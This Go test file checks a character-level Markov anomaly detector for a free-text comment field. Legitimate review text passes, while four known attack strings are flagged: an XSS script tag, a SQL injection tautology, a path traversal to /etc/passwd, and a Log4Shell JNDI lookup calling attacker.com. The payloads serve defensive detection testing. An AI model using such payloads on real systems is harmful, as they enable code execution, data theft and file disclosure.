package model

import (
	"math/bits"
	"testing"
)

// TestNumCharClassesInSync fails loudly if a CharClass atom is added or removed
// without updating NumCharClasses — the Markov table sizing depends on it.
func TestNumCharClassesInSync(t *testing.T) {
	if got := bits.Len16(uint16(ClassNonASCII)); got != NumCharClasses {
		t.Fatalf("NumCharClasses = %d, but highest atom implies %d; update the const", NumCharClasses, got)
	}
}

func TestCharMarkovAcceptsTrainingRejectsInjection(t *testing.T) {
	// A free-text comment field: natural-language values, mostly letters and
	// spaces with mild punctuation.
	train := []string{
		"great product highly recommend",
		"works as described thanks",
		"fast shipping good quality",
		"not what i expected but ok",
		"excellent value for the price",
		"would buy again very happy",
		"the color is nice and bright",
		"a bit small but still useful",
	}
	m := NewCharMarkov(train, 0.5)
	if m == nil {
		t.Fatal("model should train on non-empty values")
	}
	// Every training value passes by construction.
	for _, v := range train {
		if m.Anomalous(v) {
			t.Errorf("training value flagged anomalous: %q (score %.3f > %.3f)", v, m.Score(v), m.Threshold)
		}
	}
	// Held-out legitimate text in the same register should not be flagged.
	for _, v := range []string{"really love this item", "decent for the money"} {
		if m.Anomalous(v) {
			t.Errorf("legitimate holdout flagged: %q (score %.3f > %.3f)", v, m.Score(v), m.Threshold)
		}
	}
	// Injection payloads are punctuation-dense and structurally unlike the
	// training register — the distributional layer flags what a permissive
	// class-union regex would leak.
	for _, atk := range []string{
		`<script>alert(1)</script>`,
		`' OR '1'='1`,
		`../../etc/passwd`,
		`${jndi:ldap://attacker.com/x}`,
	} {
		if !m.Anomalous(atk) {
			t.Errorf("attack payload NOT flagged: %q (score %.3f <= %.3f)", atk, m.Score(atk), m.Threshold)
		}
	}
}

func TestCharMarkovDeterministic(t *testing.T) {
	train := []string{"alpha beta gamma", "delta epsilon", "zeta eta theta"}
	a := NewCharMarkov(train, 0.5)
	b := NewCharMarkov(train, 0.5)
	probe := []string{"alpha", "<script>", "12345", "hello world"}
	for _, v := range probe {
		if a.Score(v) != b.Score(v) {
			t.Errorf("non-deterministic score for %q: %v vs %v", v, a.Score(v), b.Score(v))
		}
	}
	if a.Threshold != b.Threshold {
		t.Errorf("non-deterministic threshold: %v vs %v", a.Threshold, b.Threshold)
	}
}

func TestCharMarkovEmpty(t *testing.T) {
	if m := NewCharMarkov(nil, 0.5); m != nil {
		t.Error("nil values should yield nil model")
	}
	if m := NewCharMarkov([]string{"", ""}, 0.5); m != nil {
		t.Error("transition-free values should yield nil model")
	}
}
